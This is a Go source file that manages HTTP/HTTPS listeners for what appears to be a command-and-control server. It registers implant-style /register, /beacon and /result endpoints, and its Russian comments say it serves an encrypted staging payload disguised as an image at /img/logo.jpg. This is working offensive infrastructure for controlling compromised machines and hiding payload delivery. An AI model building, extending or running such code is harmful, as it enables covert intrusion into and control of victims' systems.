package listeners

import (
	"context"
	"crypto/tls"
	"fmt"
	"log"
	"net/http"
	"server/stage"
	"server/transport/handles"
	"sync"
	"time"

	"server/db"
)

type Manager struct {
	mu      sync.Mutex
	servers map[int64]*http.Server // id → server
	running map[int64]bool
}

var mgr = &Manager{
	servers: make(map[int64]*http.Server),
	running: make(map[int64]bool),
}

func Start(id int64) error {
	mgr.mu.Lock()
	defer mgr.mu.Unlock()

	if mgr.running[id] {
		return fmt.Errorf("listener %d already running", id)
	}

	l, err := db.ListenerGetByID(id)
	if err != nil {
		return err
	}
	if l == nil {
		return fmt.Errorf("listener %d not found", id)
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/register", handles.HandleRegister)
	mux.HandleFunc("/beacon", handles.BeaconLoopHandler)
	mux.HandleFunc("/result", handles.ResultHandler)

	// стейджинг: картинка с зашифрованной полезной нагрузкой (<<PAYLOAD>>+base64-JSON)
	mux.HandleFunc("/img/logo.jpg", stage.Handler)
	// обратная совместимость со старым Flask-сервером (stage_local/../test.jpg)
	mux.HandleFunc("/test.jpg", stage.Handler)

	srv := &http.Server{
		Addr:    fmt.Sprintf("%s:%d", l.Host, l.Port),
		Handler: mux,
	}

	if l.Protocol == "https" {
		srv.TLSConfig = &tls.Config{
			MinVersion: tls.VersionTLS12,
		}
	}

	go func() {
		var err error
		if l.Protocol == "https" {
			err = srv.ListenAndServeTLS(l.CertFile, l.KeyFile)
		} else {
			err = srv.ListenAndServe()
		}
		if err != nil && err != http.ErrServerClosed {
			log.Printf("[listener %s] error: %v", l.Name, err)
			db.ListenerUpdateStatus(id, "error", err.Error())
		}
	}()

	mgr.servers[id] = srv
	mgr.running[id] = true
	db.ListenerUpdateStatus(id, "active", "")

	return nil
}

func Stop(id int64) error {
	mgr.mu.Lock()
	defer mgr.mu.Unlock()

	srv, ok := mgr.servers[id]
	if !ok || !mgr.running[id] {
		return fmt.Errorf("listener %d not running", id)
	}

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	if err := srv.Shutdown(ctx); err != nil {
		return err
	}

	delete(mgr.servers, id)
	delete(mgr.running, id)
	db.ListenerUpdateStatus(id, "stopped", "")

	return nil
}

func StopAll() {
	mgr.mu.Lock()
	defer mgr.mu.Unlock()

	for id, srv := range mgr.servers {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		srv.Shutdown(ctx)
		cancel()
		db.ListenerUpdateStatus(id, "stopped", "")
	}
	mgr.servers = make(map[int64]*http.Server)
	mgr.running = make(map[int64]bool)
}

func IsRunning(id int64) bool {
	mgr.mu.Lock()
	defer mgr.mu.Unlock()
	return mgr.running[id]
}

func RestoreAll() error {
	list, err := db.ListenerList()
	if err != nil {
		return err
	}

	for _, l := range list {
		if l.Status == "active" {
			if err := Start(l.ID); err != nil {
				log.Printf("[listener %s] restore failed: %v", l.Name, err)
				db.ListenerUpdateStatus(l.ID, "error", err.Error())
			}
		} else {
			db.ListenerUpdateStatus(l.ID, "stopped", "")
		}
	}

	return nil
}
